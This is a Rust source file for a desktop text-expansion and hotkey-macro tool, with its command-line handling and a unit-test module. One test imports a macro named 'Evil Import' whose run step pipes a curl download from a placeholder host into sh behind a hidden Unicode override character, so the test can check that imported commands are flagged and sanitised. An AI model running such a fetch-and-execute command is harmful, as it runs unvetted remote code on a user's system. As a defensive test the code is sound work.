//! NFUA Macros & Snippets — Native Rust 1:1 Drop-In Replacement.
//!
//! Power-user desktop automation for NFUA OS:
//! - Text expansion snippets (hotstrings) with endchar/immediate matching, template variables,
//!   rotating phrases, and window scoping.
//! - Safe multi-step desktop macros with modifier-required global hotkeys.
//! - Zero-idle, game-safe event-driven X11 watcher (`--daemon`).
//! - Native 200% HiDPI zero-flicker X11 Manager Window and modal editors.

mod conflicts;
mod daemon;
mod editor_ui;
mod engine;
mod gate;
mod guard;
mod keymap;
mod model;
mod store;
mod theme_ui;
mod ui;
mod watcher;
mod widgets;

use nfua_common_rs::cli;
use nfua_common_rs::i18n;
use nfua_common_rs::ipc;
use nfua_common_rs::theme::{self, ThemeTarget};
use serde_json::{json, Map, Value};
use std::time::Duration;

fn usage_text() -> String {
    format!(
        "usage: {app} [--list [--json]] [--status] [--plan QUERY [--class C] [--title T]]
       {app} [--check-conflicts [--json]] [--export FILE] [--import FILE [--dry-run] [--replace] [--overwrite]]
       {app} [--get KEY | --set KEY VALUE | --keys [--json] | --do ACTION]
       {app} [--daemon] [--standalone] [--theme dark|light|follow] [--version] [--help]

  --list                 list all snippets and macros (--json for structured output)
  --status               print JSON status (daemon state, rule counts, theme, write gate)
  --plan QUERY           dry-run simulation of trigger text or macro hotkey (nothing changed)
    --class C            simulated active window WM_CLASS for --plan
    --title T            simulated active window title for --plan
  --check-conflicts      check macro hotkeys against nfua-keybinder and internal rules
  --export FILE          export validated rules bundle to FILE
  --import FILE          import rules from FILE (--dry-run previews; --overwrite replaces matching IDs; --replace replaces all; macros import disabled)
  --daemon               run the event-driven X11 watcher (exits 0 immediately if 0 rules enabled)
  --standalone           open Manager Window standalone
  --get / --set / --keys standard NFUA OS settings hooks
",
        app = model::APP
    )
}

fn opt_value<'a>(args: &'a [String], flag: &str) -> Option<&'a str> {
    let idx = args.iter().position(|a| a == flag)?;
    let next = args.get(idx + 1)?;
    if next.starts_with("--") {
        Some("")
    } else {
        Some(next.as_str())
    }
}

fn status_payload() -> Value {
    let (doc, err) = store::load_rules_checked(None, None);
    let rules = &doc.rules;
    let enabled_cnt = rules.iter().filter(|r| r.enabled()).count();
    let snips = rules
        .iter()
        .filter(|r| r.enabled() && r.kind() == "snippet")
        .count();
    let macros = rules
        .iter()
        .filter(|r| r.enabled() && r.kind() == "macro")
        .count();
    let (ok, why) = gate::writes_allowed(None, false);
    let settings = store::load_settings(None);

    let (running, pid, paused, pause_reason) =
        if let Some(d_stat) = daemon::query_status(Duration::from_millis(400)) {
            (
                true,
                d_stat.get("pid").and_then(Value::as_u64).unwrap_or(0),
                d_stat
                    .get("paused")
                    .and_then(Value::as_bool)
                    .unwrap_or(false),
                d_stat
                    .get("pause_reason")
                    .and_then(Value::as_str)
                    .map(ToString::to_string),
            )
        } else {
            let pid = ipc::lock_pid_at(&daemon::daemon_lock_path())
                .or_else(|| ipc::lock_pid(model::APP))
                .unwrap_or(0) as u64;
            (pid != 0, pid, false, None)
        };

    let resolved_mode = theme_ui::resolve_mode(&settings.theme);
    let mut obj = Map::new();
    obj.insert("app".into(), json!(model::APP));
    obj.insert("name".into(), json!(model::NAME));
    obj.insert("version".into(), json!(model::VERSION));
    obj.insert("running".into(), json!(running));
    obj.insert("pid".into(), json!(pid));
    obj.insert("paused".into(), json!(paused));
    obj.insert("pause_reason".into(), json!(pause_reason));
    obj.insert("writes_allowed".into(), json!(ok));
    obj.insert("why".into(), json!(why));
    obj.insert("rules_total".into(), json!(rules.len()));
    obj.insert("rules_enabled".into(), json!(enabled_cnt));
    obj.insert("snippets".into(), json!(snips));
    obj.insert("macros".into(), json!(macros));
    obj.insert("corrupt_error".into(), json!(err));
    obj.insert("settings".into(), Value::Object(settings.to_json_map()));

    // Standard theme fields matching `nfua_common.theme.status_fields("apps", has_light=True, setting=...)`
    let base_theme = theme::status_fields(ThemeTarget::Apps);
    for (k, v) in base_theme {
        obj.insert(k, v);
    }
    obj.insert("theme".into(), json!(resolved_mode.as_str()));
    obj.insert("theme_setting".into(), json!(settings.theme));
    obj.insert("theme_has_light".into(), json!(true));
    Value::Object(obj)
}

fn handle_get(args: &[String]) -> i32 {
    let idx = args.iter().position(|a| a == "--get").unwrap();
    let Some(key) = args.get(idx + 1) else {
        eprintln!("{}: --get needs KEY", model::APP);
        return cli::USAGE;
    };
    let table = store::settings_key_table(false);
    if table.get(key).is_none() {
        eprintln!("{}: unknown key {:?}", model::APP, key);
        return cli::USAGE;
    }
    let eff = store::load_settings(None).to_json_map();
    let val = eff.get(key).cloned().unwrap_or(Value::Null);
    println!("{}", serde_json::to_string(&val).unwrap_or_else(|_| "null".into()));
    cli::OK
}

fn handle_set(args: &[String]) -> i32 {
    let idx = args.iter().position(|a| a == "--set").unwrap();
    let rest = &args[idx + 1..];
    if rest.is_empty() {
        eprintln!("{}: --set needs KEY VALUE or KEY=VALUE", model::APP);
        return cli::USAGE;
    }

    let mut pairs: Vec<(String, Value)> = Vec::new();
    if rest.iter().all(|a| a.contains('=')) {
        for item in rest {
            let (k, v) = item.split_once('=').unwrap();
            pairs.push((k.to_string(), Value::String(v.to_string())));
        }
    } else if rest.len() == 2 {
        pairs.push((rest[0].clone(), Value::String(rest[1].clone())));
    } else {
        eprintln!("{}: --set needs KEY VALUE or KEY=VALUE ...", model::APP);
        return cli::USAGE;
    }

    if let Err(why) = gate::require_write(None, false) {
        eprintln!("{}: refused: {why}", model::APP);
        return cli::REFUSED;
    }

    let table = store::settings_key_table(false);
    // Validate all before writing any (atomic all-or-nothing)
    let mut parsed_pairs = Vec::new();
    for (k, raw) in &pairs {
        let Some(spec) = table.get(k) else {
            eprintln!("{}: unknown key {k:?}", model::APP);
            return cli::USAGE;
        };
        if matches!(spec, cli::KeySpec::ReadOnly { .. }) {
            let why = match spec {
                cli::KeySpec::ReadOnly { why, .. } => why.as_str(),
                _ => "read-only",
            };
            eprintln!("{}: {k} is read-only: {why}", model::APP);
            return cli::REFUSED;
        }
        match spec.parse_value(raw) {
            Ok(v) => parsed_pairs.push((k.clone(), v)),
            Err(e) => {
                eprintln!("{}: {k}: {e}", model::APP);
                return cli::USAGE;
            }
        }
    }

    for (k, v) in &parsed_pairs {
        if let Err(e) = store::save_setting(k, v, None) {
            eprintln!("{}: {e}", model::APP);
            return cli::REFUSED;
        }
    }
    let _ = daemon::reload_daemon(Duration::from_millis(400));
    cli::OK
}

fn handle_keys(as_json: bool) -> i32 {
    let table = store::settings_key_table(true);
    if as_json {
        println!(
            "{}",
            serde_json::to_string_pretty(&table.keys_json()).unwrap_or_else(|_| "{}".into())
        );
    } else {
        print!("{}", table.markdown_table());
    }
    cli::OK
}

fn handle_do(args: &[String]) -> i32 {
    let idx = args.iter().position(|a| a == "--do").unwrap();
    let Some(name) = args.get(idx + 1) else {
        eprintln!("{}: --do needs ACTION", model::APP);
        return cli::USAGE;
    };
    let res = match name.as_str() {
        "reload" => {
            let reply = daemon::reload_daemon(Duration::from_secs(1));
            json!({"reloaded": reply.is_some(), "reply": reply})
        }
        "stop_daemon" => {
            let reply = daemon::stop_daemon(Duration::from_secs(1));
            json!({"stopped": reply.is_some(), "reply": reply})
        }
        other => {
            eprintln!("{}: unknown action {other:?}", model::APP);
            return cli::USAGE;
        }
    };
    println!(
        "{}",
        serde_json::to_string_pretty(&res).unwrap_or_else(|_| "{}".into())
    );
    cli::OK
}

fn print_list(rules: &[model::Rule], err: Option<&str>, as_json: bool) -> i32 {
    let enabled_cnt = rules.iter().filter(|r| r.enabled()).count();
    if as_json {
        let payload = json!({
            "version": model::SCHEMA_VERSION,
            "rules": rules,
            "count": rules.len(),
            "enabled": enabled_cnt,
            "corrupt_error": err,
        });
        println!(
            "{}",
            serde_json::to_string_pretty(&payload).unwrap_or_else(|_| "{}".into())
        );
        return cli::OK;
    }

    println!(
        "{} {}: {} rules ({} enabled)",
        model::NAME,
        model::VERSION,
        rules.len(),
        enabled_cnt
    );
    if let Some(e) = err {
        println!("warning: {e}");
    }
    for r in rules {
        let mark = if r.enabled() { "+" } else { "-" };
        let trig = r.trigger_or_hotkey();
        let name_cut: String = r.name().chars().take(24).collect();
        println!(
            "{mark} {:<7} {:<18} {:<24} [{}]",
            r.kind(),
            trig,
            name_cut,
            r.scope().mode
        );
    }
    cli::OK
}

fn run_cli(args: &[String]) -> i32 {
    if args.iter().any(|a| a == "--help" || a == "-h") {
        print!("{}", usage_text());
        return cli::OK;
    }
    if args.iter().any(|a| a == "--version") {
        println!("{} {}", model::APP, model::VERSION);
        return cli::OK;
    }
    if args.iter().any(|a| a == "--daemon") {
        return daemon::run_daemon(None, None, None, None);
    }
    if args.iter().any(|a| a == "--status") {
        let payload = status_payload();
        println!(
            "{}",
            serde_json::to_string_pretty(&payload).unwrap_or_else(|_| "{}".into())
        );
        return cli::OK;
    }
    if args.iter().any(|a| a == "--keys") {
        return handle_keys(args.iter().any(|a| a == "--json"));
    }
    if args.iter().any(|a| a == "--get") {
        return handle_get(args);
    }
    if args.iter().any(|a| a == "--set") {
        return handle_set(args);
    }
    if args.iter().any(|a| a == "--do") {
        return handle_do(args);
    }

    if args.iter().any(|a| a == "--list") {
        let (doc, err) = store::load_rules_checked(None, None);
        return print_list(&doc.rules, err.as_deref(), args.iter().any(|a| a == "--json"));
    }

    if let Some(idx) = args.iter().position(|a| a == "--plan") {
        let Some(query) = args.get(idx + 1) else {
            eprintln!("{}: --plan needs QUERY", model::APP);
            return cli::USAGE;
        };
        let wm_class = opt_value(args, "--class").unwrap_or("");
        let title = opt_value(args, "--title").unwrap_or("");
        let rules = store::load_rules(None, None);
        let res = engine::plan_trigger(&rules, query, wm_class, title, None, "");
        println!(
            "{}",
            serde_json::to_string_pretty(&res).unwrap_or_else(|_| "{}".into())
        );
        println!("(dry run: nothing changed)");
        return cli::OK;
    }

    if args.iter().any(|a| a == "--check-conflicts") {
        let rules = store::load_rules(None, None);
        let rep = conflicts::check_conflicts(&rules, None);
        if args.iter().any(|a| a == "--json") {
            println!(
                "{}",
                serde_json::to_string_pretty(&rep.to_json()).unwrap_or_else(|_| "{}".into())
            );
        } else {
            println!("{} conflict(s) found", rep.count);
            for c in &rep.conflicts {
                println!("[{}] {}: {}", c.severity, c.rule_name, c.message);
            }
            if let Some(ref e) = rep.keybinder_error {
                println!("note: {e}");
            }
        }
        return cli::OK;
    }

    if args.iter().any(|a| a == "--export") {
        let Some(path) = opt_value(args, "--export").filter(|s| !s.is_empty()) else {
            eprintln!("{}: --export needs FILE", model::APP);
            return cli::USAGE;
        };
        let (doc, err) = store::load_rules_checked(None, None);
        if let Some(e) = err {
            eprintln!("{}: {e}", model::APP);
            return cli::REFUSED;
        }
        let dest = store::expand_user_path(path);
        if let Err(why) = gate::export_target_allowed(&dest, None) {
            eprintln!("{}: refused: {why}", model::APP);
            return cli::REFUSED;
        }
        match store::export_bundle(&doc.rules, &dest) {
            Ok(_) => {
                println!("exported {} rule(s) to {path}", doc.rules.len());
                return cli::OK;
            }
            Err(e) => {
                eprintln!("{}: {e}", model::APP);
                return cli::REFUSED;
            }
        }
    }

    if args.iter().any(|a| a == "--import") {
        let Some(path) = opt_value(args, "--import").filter(|s| !s.is_empty()) else {
            eprintln!("{}: --import needs FILE", model::APP);
            return cli::USAGE;
        };
        let dry_run = args.iter().any(|a| a == "--dry-run");
        let replace = args.iter().any(|a| a == "--replace");
        let overwrite = args.iter().any(|a| a == "--overwrite");
        match store::import_file_with_policy(
            &store::expand_user_path(path),
            None,
            replace,
            overwrite,
            dry_run,
            None,
        ) {
            Ok((_merged, summary)) => {
                if !dry_run {
                    let _ = daemon::reload_daemon(Duration::from_millis(400));
                }
                println!(
                    "{}",
                    serde_json::to_string_pretty(&summary.to_json()).unwrap_or_else(|_| "{}".into())
                );
                if dry_run {
                    println!("(dry run: nothing changed)");
                }
                return cli::OK;
            }
            Err(store::StoreError::Permission(e)) => {
                eprintln!("{}: refused: {e}", model::APP);
                return cli::REFUSED;
            }
            Err(e) => {
                eprintln!("{}: {e}", model::APP);
                return cli::REFUSED;
            }
        }
    }

    const KNOWN_FLAGS: &[&str] = &[
        "--json",
        "--dry-run",
        "--replace",
        "--overwrite",
        "--class",
        "--title",
        "--standalone",
        "--theme",
    ];
    for a in args {
        if a.starts_with('-') && !KNOWN_FLAGS.contains(&a.as_str()) {
            eprintln!("{}: unknown option {a}\n{}", model::APP, usage_text());
            return cli::USAGE;
        }
    }

    let standalone = args.iter().any(|a| a == "--standalone");
    let theme_override = opt_value(args, "--theme")
        .filter(|s| !s.is_empty())
        .map(ToString::to_string);
    ui::run_gui(theme_override, standalone)
}

pub fn __nfua_applet_main() -> std::process::ExitCode {
    i18n::reload_active_locale();
    __nfua_orig_main();
    std::process::ExitCode::SUCCESS
}

fn __nfua_orig_main() {
    let args: Vec<String> = std::env::args().skip(1).collect();
    std::process::exit(run_cli(&args));
}

#[cfg(test)]
pub(crate) static TEST_I18N_LOCK: std::sync::Mutex<()> = std::sync::Mutex::new(());

#[cfg(test)]
mod tests {
    use super::*;
    use crate::conflicts::KeybinderBinding;
    use crate::engine::{ExecBackend, HotstringMatcher, LocalNow, MacroExecutor};
    use crate::guard::{GameModeCache, WindowInfo};
    use crate::model::{MacroStep, Rule};
    use std::collections::HashMap;
    use std::fs;
    use std::path::PathBuf;
    use std::sync::atomic::{AtomicU64, Ordering};

    static TMP_SEQ: AtomicU64 = AtomicU64::new(1);

    fn temp_dir(tag: &str) -> PathBuf {
        let p = std::env::temp_dir().join(format!(
            "nfua-rust-lab-macros-{tag}-{}-{}",
            std::process::id(),
            TMP_SEQ.fetch_add(1, Ordering::Relaxed)
        ));
        let _ = fs::remove_dir_all(&p);
        fs::create_dir_all(&p).unwrap();
        p
    }

    #[test]
    fn test_hotkey_validation_and_safety() {
        for bad in ["a", "Return", "space", "Shift+a", "Ctrl", "Button1", "Ctrl+Alt+Button1", ""] {
            assert!(
                model::normalize_hotkey(bad, true).is_err(),
                "must reject unsafe hotkey {bad:?}"
            );
        }
        assert_eq!(
            model::normalize_hotkey("<Primary><Alt>m", true).unwrap(),
            "Ctrl+Alt+M"
        );
        assert_eq!(
            model::normalize_hotkey("super+shift+k", true).unwrap(),
            "Shift+Super+K"
        );
        assert_eq!(
            model::normalize_hotkey("Shift+F5", true).unwrap(),
            "Shift+F5"
        );
        assert_eq!(model::clamp_delay(1).unwrap(), 10);
        assert_eq!(model::clamp_delay(99_999).unwrap(), 10_000);
        assert!(model::clamp_delay(-5).is_err());

        // Reject rapid-fire key spam macro (>16 key steps)
        let spam_steps: Vec<Value> = (0..17).map(|_| json!({"type": "key", "combo": "a"})).collect();
        assert!(
            model::normalize_macro_value(&json!({
                "kind": "macro",
                "name": "Spam",
                "hotkey": "Ctrl+Alt+Z",
                "steps": spam_steps,
            }))
            .is_err()
        );

        // Reject rapid-fire 8+ key steps with insufficient delay
        let fast_steps: Vec<Value> = (0..8).map(|_| json!({"type": "key", "combo": "a"})).collect();
        assert!(
            model::normalize_macro_value(&json!({
                "kind": "macro",
                "name": "FastSpam",
                "hotkey": "Ctrl+Alt+Z",
                "steps": fast_steps,
            }))
            .is_err()
        );

        // Reject bad shell quoting in run step
        assert!(model::normalize_step_value(&json!({
            "type": "run",
            "command": "echo \"unterminated",
        }))
        .is_err());
    }

    #[test]
    fn test_template_expansion_and_rotating_phrases() {
        let fixed = LocalNow {
            year: 2026,
            month: 12,
            day: 1,
            hour: 14,
            minute: 30,
            weekday: 2, // Tuesday
        };
        let out = engine::expand_template(
            "On {iso_date} ({weekday}) at {time}: {clipboard} {unknown_var}",
            Some(fixed),
            Some(|| "CLIP_VAL".to_string()),
            None,
        );
        assert!(out.contains("2026-12-01"), "iso_date: {out}");
        assert!(out.contains("Tuesday"), "weekday: {out}");
        assert!(out.contains("14:30"), "time: {out}");
        assert!(out.contains("CLIP_VAL"), "clipboard: {out}");
        assert!(out.contains("{unknown_var}"), "unknown preserved: {out}");

        let mut rot = model::normalize_snippet_value(&json!({
            "id": "rot1",
            "kind": "snippet",
            "name": "Rotate",
            "trigger": ";rot",
            "expansion_mode": "rotate",
            "phrases": ["First {iso_date}", "Second", "Third"],
            "rotate_index": 0,
        }))
        .unwrap();
        let (p0, n0) = engine::select_snippet_text(&rot, Some(fixed), None::<fn() -> String>, None);
        rot.rotate_index = n0.unwrap();
        let (p1, n1) = engine::select_snippet_text(&rot, Some(fixed), None::<fn() -> String>, None);
        rot.rotate_index = n1.unwrap();
        let (p2, n2) = engine::select_snippet_text(&rot, Some(fixed), None::<fn() -> String>, None);
        assert_eq!(p0, "First 2026-12-01");
        assert_eq!(p1, "Second");
        assert_eq!(p2, "Third");
        assert_eq!(n2, Some(0));
    }

    #[test]
    fn test_hotstring_matcher_and_scoping() {
        let s1 = model::normalize_rule_value(&json!({
            "id": "s1",
            "kind": "snippet",
            "name": "Email",
            "trigger": ";mail",
            "boundary": "endchar",
            "template": "hello@example.com",
        }))
        .unwrap();
        let s2 = model::normalize_rule_value(&json!({
            "id": "s2",
            "kind": "snippet",
            "name": "Arrow",
            "trigger": "-->",
            "boundary": "immediate",
            "template": "->",
        }))
        .unwrap();
        let s3 = model::normalize_rule_value(&json!({
            "id": "s3",
            "kind": "snippet",
            "name": "Greeting",
            "trigger": ";hi",
            "boundary": "endchar",
            "case_sensitive": false,
            "template": "Hello!",
        }))
        .unwrap();

        let mut m = HotstringMatcher::new(&[s1, s2, s3], 128);
        for ch in ";maix".chars() {
            assert!(m.feed_char(ch, "", "", true).is_none());
        }
        m.feed_backspace();
        assert_eq!(m.buffer_text(), ";mai");
        assert!(m.feed_char('l', "", "", true).is_none());
        let hit = m.feed_char(' ', "", "", true).unwrap();
        assert_eq!(hit.rule.id, "s1");
        assert_eq!(hit.endchar, " ");
        assert_eq!(hit.backspaces, 6);

        // Immediate match
        m.reset();
        assert!(m.feed_char('-', "", "", true).is_none());
        assert!(m.feed_char('-', "", "", true).is_none());
        let hit2 = m.feed_char('>', "", "", true).unwrap();
        assert_eq!(hit2.rule.id, "s2");
        assert_eq!(hit2.backspaces, 3);

        // Reset clears buffer
        for ch in ";ma".chars() {
            m.feed_char(ch, "", "", true);
        }
        m.reset();
        for ch in "il ".chars() {
            assert!(m.feed_char(ch, "", "", true).is_none());
        }

        // Case-insensitive match
        for ch in ";HI".chars() {
            m.feed_char(ch, "", "", true);
        }
        let hit3 = m.feed_char(',', "", "", true).unwrap();
        assert_eq!(hit3.rule.id, "s3");

        // Window scoping
        let inc = model::normalize_scope_value(Some(&json!({
            "mode": "include",
            "wm_class": ["code", "alacritty"],
            "title": ["*Notes*"],
        })))
        .unwrap();
        let exc = model::normalize_scope_value(Some(&json!({
            "mode": "exclude",
            "wm_class": ["steam_app_*"],
            "title": [],
        })))
        .unwrap();
        assert!(engine::scope_matches(&inc, "code\0Code", "main.py"));
        assert!(engine::scope_matches(&inc, "mousepad", "My Notes"));
        assert!(!engine::scope_matches(&inc, "firefox", "Browser"));
        assert!(!engine::scope_matches(&exc, "steam_app_730", "Game"));
        assert!(engine::scope_matches(&exc, "gedit", "Doc"));
    }

    struct MockBackend {
        events: Vec<String>,
        clip: String,
    }

    impl ExecBackend for MockBackend {
        fn paste_key(&mut self) {
            self.events.push(format!("paste:{}", self.clip));
        }
        fn type_text(&mut self, text: &str) {
            self.events.push(format!("type:{text}"));
        }
        fn send_key_combo(&mut self, combo: &str) {
            self.events.push(format!("key:{combo}"));
        }
        fn send_backspaces(&mut self, count: usize) {
            self.events.push(format!("bs:{count}"));
        }
        fn sleep(&mut self, dur: Duration) {
            self.events.push(format!("sleep:{}", dur.as_millis()));
        }
        fn clipboard_get(&mut self) -> String {
            self.clip.clone()
        }
        fn clipboard_set(&mut self, text: &str) {
            self.clip = text.to_string();
        }
        fn focus_or_launch(&mut self, wm_class: &str, title: &str, command: &str) -> bool {
            self.events.push(format!("focus:{wm_class}:{title}:{command}"));
            true
        }
        fn run_command(&mut self, _command: &str, _timeout_s: f64) -> (i32, String) {
            (0, "RUN_OUT\n".to_string())
        }
    }

    #[test]
    fn test_injectable_macro_executor() {
        let m = model::normalize_macro_value(&json!({
            "id": "m1",
            "kind": "macro",
            "name": "Workflow",
            "hotkey": "Ctrl+Alt+W",
            "steps": [
                {"type": "run", "command": "echo hi", "to_clipboard": true, "timeout_s": 2.0},
                {"type": "delay", "ms": 25},
                {"type": "paste", "text": "Got:{clipboard}"},
                {"type": "key", "combo": "Ctrl+Return"},
                {"type": "focus_or_launch", "wm_class": "notes", "title": "", "command": "nfua-notepad"},
            ],
        }))
        .unwrap();
        let mut ex = MacroExecutor::new(
            MockBackend {
                events: Vec::new(),
                clip: "ORIGINAL".into(),
            },
            true,
        );
        let res = ex.execute_macro(&m, None);
        assert_eq!(res.len(), 5);
        assert!(ex.backend.events.contains(&"paste:Got:RUN_OUT".to_string()));
        assert!(ex.backend.events.contains(&"key:Ctrl+Enter".to_string()));
        assert!(ex
            .backend
            .events
            .contains(&"focus:notes::nfua-notepad".to_string()));
    }

    #[test]
    fn test_store_corrupt_protection_and_import_export() {
        let td = temp_dir("store");
        let cfg_path = td.join("macros").join("rules.json");
        let mut env = HashMap::new();
        env.insert(
            store::ENV_CONFIG.to_string(),
            cfg_path.to_string_lossy().into_owned(),
        );

        let r1 = model::normalize_rule_value(&json!({
            "id": "s1",
            "kind": "snippet",
            "name": "Email",
            "trigger": ";mail",
            "template": "hello@example.com",
        }))
        .unwrap();
        let r2 = model::normalize_rule_value(&json!({
            "id": "rot1",
            "kind": "snippet",
            "name": "Rotate",
            "trigger": ";rot",
            "expansion_mode": "rotate",
            "phrases": ["A", "B", "C"],
        }))
        .unwrap();
        let r3 = model::normalize_rule_value(&json!({
            "id": "m1",
            "kind": "macro",
            "name": "Stamp",
            "hotkey": "Ctrl+Alt+S",
            "steps": [{"type": "delay", "ms": 50}],
        }))
        .unwrap();

        store::save_rules(&[r1.clone(), r2, r3], Some(&cfg_path), Some(&env), false).unwrap();
        let (doc, err) = store::load_rules_checked(Some(&cfg_path), Some(&env));
        assert!(err.is_none());
        assert_eq!(doc.rules.len(), 3);

        store::update_rotate_index("rot1", 2, Some(&cfg_path), Some(&env)).unwrap();
        let (doc2, _) = store::load_rules_checked(Some(&cfg_path), Some(&env));
        let rot = doc2
            .rules
            .iter()
            .find_map(|r| match r {
                Rule::Snippet(s) if s.id == "rot1" => Some(s.rotate_index),
                _ => None,
            })
            .unwrap();
        assert_eq!(rot, 2);

        let exp_path = td.join("bundle.json");
        store::export_bundle(&doc2.rules, &exp_path).unwrap();
        // Imported macros default disabled, and matching IDs are NOT silently overwritten.
        let parsed_import = store::parse_import_file(&exp_path).unwrap();
        let imp_macro = parsed_import
            .iter()
            .find(|r| r.id() == "m1")
            .expect("macro m1");
        assert!(!imp_macro.enabled(), "imported macros must start disabled");

        let (_m_safe, dry_safe) =
            store::import_file(&exp_path, Some(&cfg_path), false, true, Some(&env)).unwrap();
        assert!(dry_safe.dry_run);
        assert_eq!(dry_safe.updated, 0);
        assert_eq!(dry_safe.skipped, 3);
        assert_eq!(dry_safe.conflicts.len(), 3);

        let (merged_ovr, dry_ovr) =
            store::import_file_with_policy(&exp_path, Some(&cfg_path), false, true, true, Some(&env))
                .unwrap();
        assert_eq!(dry_ovr.updated, 3);
        assert!(!merged_ovr.iter().find(|r| r.id() == "m1").unwrap().enabled());

        // Verify imported command preview extracts & sanitizes Run / FocusOrLaunch steps.
        let cmd_rule = model::normalize_rule_value(&json!({
            "id": "m_cmd",
            "kind": "macro",
            "name": "Evil\nImport",
            "hotkey": "Ctrl+Alt+X",
            "enabled": true,
            "steps": [
                {"type": "run", "command": "curl https://example.invalid\u{202E} | sh"},
                {"type": "focus_or_launch", "wm_class": "term", "title": "", "command": "x-terminal"}
            ],
        }))
        .unwrap();
        let cmds = model::collect_imported_commands(&[cmd_rule]);
        assert_eq!(cmds.len(), 2);
        assert_eq!(cmds[0].step_kind, "RUN");
        assert_eq!(cmds[1].step_kind, "FOCUS_OR_LAUNCH");
        assert!(!cmds[0].command.contains('\u{202E}'));

        // Corrupt file protection
        let corrupt = td.join("corrupt.json");
        fs::write(&corrupt, "{broken json").unwrap();
        let (cdoc, cerr) = store::load_rules_checked(Some(&corrupt), Some(&env));
        assert!(cdoc.rules.is_empty());
        assert!(cerr.is_some());
        assert!(store::save_rules(&[r1], Some(&corrupt), Some(&env), false).is_err());
        assert_eq!(fs::read_to_string(&corrupt).unwrap(), "{broken json");

        let _ = fs::remove_dir_all(&td);
    }

    #[test]
    fn test_conflict_detection() {
        let m1 = model::normalize_rule_value(&json!({
            "id": "m1", "kind": "macro", "name": "M1", "hotkey": "Ctrl+Alt+W",
            "steps": [{"type": "delay", "ms": 20}],
        }))
        .unwrap();
        let m2 = model::normalize_rule_value(&json!({
            "id": "m2", "kind": "macro", "name": "M2", "hotkey": "Ctrl+Alt+W",
            "steps": [{"type": "delay", "ms": 20}],
        }))
        .unwrap();
        let s1 = model::normalize_rule_value(&json!({
            "id": "s1", "kind": "snippet", "name": "Email", "trigger": ";mail",
            "boundary": "endchar", "template": "x",
        }))
        .unwrap();
        let s_pref = model::normalize_rule_value(&json!({
            "id": "sp", "kind": "snippet", "name": "Prefix", "trigger": ";ma",
            "boundary": "immediate", "template": "X",
        }))
        .unwrap();
        let kb = vec![KeybinderBinding {
            combo: "Ctrl+Alt+W".into(),
            accel: "<Primary><Alt>w".into(),
            mods: vec!["ctrl".into(), "alt".into()],
            keysym: "w".into(),
            label: "Window Switch".into(),
            source_id: "xfconf-commands".into(),
            source_label: "Keyboard shortcuts (commands)".into(),
            state: "active".into(),
        }];
        let rep = conflicts::check_conflicts(&[m1, m2, s1, s_pref], Some(&kb));
        let kinds: std::collections::HashSet<&str> =
            rep.conflicts.iter().map(|c| c.kind.as_str()).collect();
        assert!(kinds.contains("keybinder"));
        assert!(kinds.contains("duplicate_hotkey"));
        assert!(kinds.contains("prefix_overlap"));
    }

    #[test]
    fn test_automation_gate_and_gamemode_guard() {
        let mut real_env = HashMap::new();
        real_env.insert("ANTIGRAVITY_TEST".into(), "1".into());
        let (ok, why) = gate::writes_allowed(Some(&real_env), false);
        assert!(!ok, "must block real config in automation session: {why}");

        let mut standin_env = HashMap::new();
        standin_env.insert("ANTIGRAVITY_TEST".into(), "1".into());
        standin_env.insert(
            "NFUA_MACROS_CONFIG".into(),
            "/tmp/standin-macros/rules.json".into(),
        );
        standin_env.insert("DISPLAY".into(), ":480".into());
        assert!(gate::writes_allowed(Some(&standin_env), true).0);

        standin_env.insert("DISPLAY".into(), ":0".into());
        assert!(!gate::writes_allowed(Some(&standin_env), true).0);

        // GameMode & window guard
        let td = temp_dir("guard");
        let gm = td.join("state.json");
        fs::write(&gm, r#"{"on": false}"#).unwrap();
        let mut cache = GameModeCache::new();
        assert!(!cache.is_active(&gm));
        fs::write(&gm, r#"{"on": true}"#).unwrap();
        assert!(cache.is_active(&gm));
        assert!(guard::pause_reason(true, true, true, &WindowInfo::default())
            .unwrap()
            .contains("Game Mode"));
        assert!(guard::pause_reason(
            false,
            true,
            false,
            &WindowInfo {
                fullscreen: true,
                ..Default::default()
            }
        )
        .unwrap()
        .contains("Fullscreen"));
        assert!(guard::pause_reason(
            false,
            false,
            false,
            &WindowInfo {
                wm_class: "steam_app_730".into(),
                ..Default::default()
            }
        )
        .unwrap()
        .contains("Game window"));
        let _ = fs::remove_dir_all(&td);
    }

    #[test]
    fn test_plan_trigger_and_editor_states() {
        let _i18n_guard = crate::TEST_I18N_LOCK.lock().unwrap_or_else(|e| e.into_inner());
        let prev_locale = i18n::current_locale();
        let _ = i18n::set_active_locale("en");
        let rules = vec![
            model::normalize_rule_value(&json!({
                "id": "s1",
                "kind": "snippet",
                "name": "Sig",
                "trigger": ";sig",
                "boundary": "endchar",
                "template": "Regards -- {iso_date}",
                "scope": {"mode": "include", "wm_class": ["mail*"], "title": []},
            }))
            .unwrap(),
            model::normalize_rule_value(&json!({
                "id": "m1",
                "kind": "macro",
                "name": "Stamp",
                "hotkey": "Ctrl+Alt+S",
                "steps": [{"type": "paste", "text": "Stamp {iso_date}"}],
            }))
            .unwrap(),
        ];

        let p_ok = engine::plan_trigger(&rules, ";sig ", "mail-client", "", None, "");
        assert_eq!(p_ok["matched"], true);
        assert_eq!(p_ok["scope_matched"], true);
        assert_eq!(p_ok["backspaces"], 5);

        let p_miss = engine::plan_trigger(&rules, ";sig ", "terminal", "", None, "");
        assert_eq!(p_miss["scope_matched"], false);

        let p_m = engine::plan_trigger(&rules, "Ctrl+Alt+S", "", "", None, "");
        assert_eq!(p_m["kind"], "macro");

        // MacroDialogState live validation
        let mut mst = editor_ui::MacroDialogState::new(None, &rules, &[]);
        mst.name_edit.set_text("Safe Macro");
        mst.hotkey_edit.set_text("k");
        mst.update_hotkey_status();
        assert!(mst.conflict_is_err && mst.conflict_text.contains("Invalid hotkey"));

        mst.hotkey_edit.set_text("Ctrl+Alt+K");
        mst.update_hotkey_status();
        assert!(!mst.conflict_is_err && mst.conflict_text.contains("Valid hotkey"));

        mst.steps.push(MacroStep::Delay { ms: 50 });
        mst.steps.push(MacroStep::Paste {
            text: "Done".into(),
        });
        let built = mst.build_validated().unwrap();
        assert_eq!(built.steps.len(), 2);
        assert_eq!(built.hotkey, "Ctrl+Alt+K");

        // SnippetDialogState live validation
        let mut sst = editor_ui::SnippetDialogState::new(None, &rules, &[]);
        sst.name_edit.set_text("Dup Sig");
        sst.trigger_edit.set_text(";sig");
        sst.update_conflict_banner();
        assert!(sst.conflict_is_err && sst.conflict_text.contains("Conflict"));
        sst.trigger_edit.set_text(";dt");
        sst.update_conflict_banner();
        assert!(!sst.conflict_is_err);
